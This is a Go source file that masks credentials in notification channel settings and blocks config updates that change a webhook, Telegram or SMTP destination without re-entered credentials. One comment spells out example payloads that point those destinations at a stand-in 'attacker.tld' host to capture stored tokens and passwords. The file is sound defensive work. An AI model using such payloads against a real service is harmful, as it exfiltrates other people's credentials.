package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix of masked values. API responses replace real credentials with values carrying this prefix,
// and the update API treats a value with this prefix as "keep the stored value unchanged".
//
// A prefix rather than an empty string or a fixed constant, so a bit of identifying information can be carried along
// (see MaskedValue), letting users tell "which robot this is" without pasting the key again.
const MaskedPrefix = "__masked__"

// MaskedValue builds a masked value:
//
//	"__masked__"              original too short, no hint given
//	"__masked__:…ab12cd"      carries the last 6 characters of the original as an identification hint
//
// Exposing only the last 6 is deliberate: the identifying part of a Webhook URL is at the end (WeCom key,
// Feishu robot id), while the prefix is identical across robots and useless. 6 characters are not enough
// to reconstruct the credential, but enough to recognize "that is my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (echoed by the API and not modified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with this channel's credential fields replaced by masked values.
//
// An unknown channel type returns an empty map rather than the original config: better the UI show "config unavailable"
// than echo back raw content that may contain credentials when the channel type cannot be identified.
// Non-credential fields are kept as is so the UI can display them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers Nested structures such as headers are treated as one credential: deciding per sub-key would require each channel
		// to declare another set of "which sub-keys are credentials", with complexity far beyond the gain.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the target address changed but the caller did not state
// the credential fields". It is returned instead of silently allowing or silently dropping credentials; see PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not explicitly stated
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "The target address (" + strings.Join(e.Changed, ", ") + ") has changed; please also re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + "): enter new values, or leave them empty explicitly to mean no credentials are needed. " +
		"The old credentials are only valid for the old address; keeping them would hand them to the new address."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of "target address changed".
//
// It replaces the bare MergeConfig on the channel update path, closing this path, which was verified to work:
// target address (where to send) and credentials (which identity to send as) are two separate sets of fields, and MergeConfig
// keeps the stored value for "keys not mentioned". So anyone able to PATCH a channel only had to **change the address
// and say nothing about credentials** to make the server send the real stored credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS then hands over user name and password
//
// This path is completely silent and does not rely on redirects (so refusing cross-host redirects does not stop it),
// and it directly defeats the goal of this package's masking: "credentials are not echoed to the browser".
//
// Rule: whenever any destination key changes to a new value, the caller must explicitly state **every** credential key:
//   - give a new value → use it
//   - pass an empty string explicitly → the field no longer needs a credential (keeps clear semantics)
//   - echo the masked value back / simply omit the key → refuse
//
// The third is refused too because "masked value" means precisely "keep the old credential", which is
// valid only for the old address. Deliberately no "drop credentials automatically": for optional credential fields
// (webhook headers, email password) that would silently become "authentication gone but the API returns 200",
// harder to troubleshoot than an error. Better to have the operator fill it in once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (such as webhook headers being an object) has a masked literal embedded,
	// the caller stuffed the "keep original" sentinel inside the structure. MergeConfig only treats "a string
	// with the prefix" as masked; this shape would be stored as an ordinary object, and the literal
	// "__masked__" would really land in the database, with authentication silently failing afterwards and no error. Better to refuse.
	//
	// This check must be at the **very front**: when the address is unchanged there is an early return, so placing it later would
	// cover only the "address changed" path (the first version was placed wrongly like that, and the test caught it).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that were really changed. A masked value counts as "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged: ordinary merge (masked values keep the original, empty strings clear, the rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require every credential key to be stated explicitly.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers refuses submissions that embed the mask sentinel inside non-string structures.
//
// The premise of masking is "the whole value is a string". An object field such as webhook headers
// can only be masked as a whole (written as the string "__masked__") or submitted as a whole; putting the sentinel inside the object
// neither expresses "keep unchanged" nor avoids being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s contains the mask marker %q: the field can only be left empty as a whole to keep the current value, or submitted as a whole new value; mask placeholders cannot be embedded inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. JSON serialization is used so that
// type differences are handled: the frontend submits the port as a number while the database returns float64, and == would misjudge.
//
// "Empty" must be normalized before comparing: an empty string and "key absent" are the same state in this config model,
// because MergeConfig treats an empty string as explicit clearing and deletes the key. Without normalization, an
// optional destination field that is always left empty (Telegram's base_url is the only such field: empty means
// the official address) goes down this path:——
//
//	created storing base_url:""  →  on the first save MergeConfig deletes the key
//	→ on the second save incoming is "", stored lacks the key, judged as "address changed"
//	→ credential is a masked value → 400 "target address changed, please fill in the credential fields again"
//
// and every save afterwards fails unless the user pastes the Bot Token again, although they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is "empty".
// The rule must match MergeConfig's clearing test (strings.TrimSpace(s) == ""),
// otherwise there is a gap where "MergeConfig thinks it should be deleted while sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, used to update channel config.
//
// Rules:
//   - incoming keys whose value in incoming is masked → keep the stored original (the user did not change the field)
//   - incoming keys whose value in incoming is an empty string → explicit clear, delete the key
//   - other keys → overwrite with the incoming value
//   - stored keys in stored but not in incoming → keep (partial update semantics)
//
// Whether an empty string means "clear" must be explicit: frontend forms submit unfilled fields as empty strings,
// and if treated as valid values they would really clear the "leave empty to keep the original" fields.
// Explicit clearing is chosen here because a user who wants to clear a wrongly set field has no other way to express it
// (dropping the field could distinguish "not provided" from "provided empty", but the UI has no use for that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
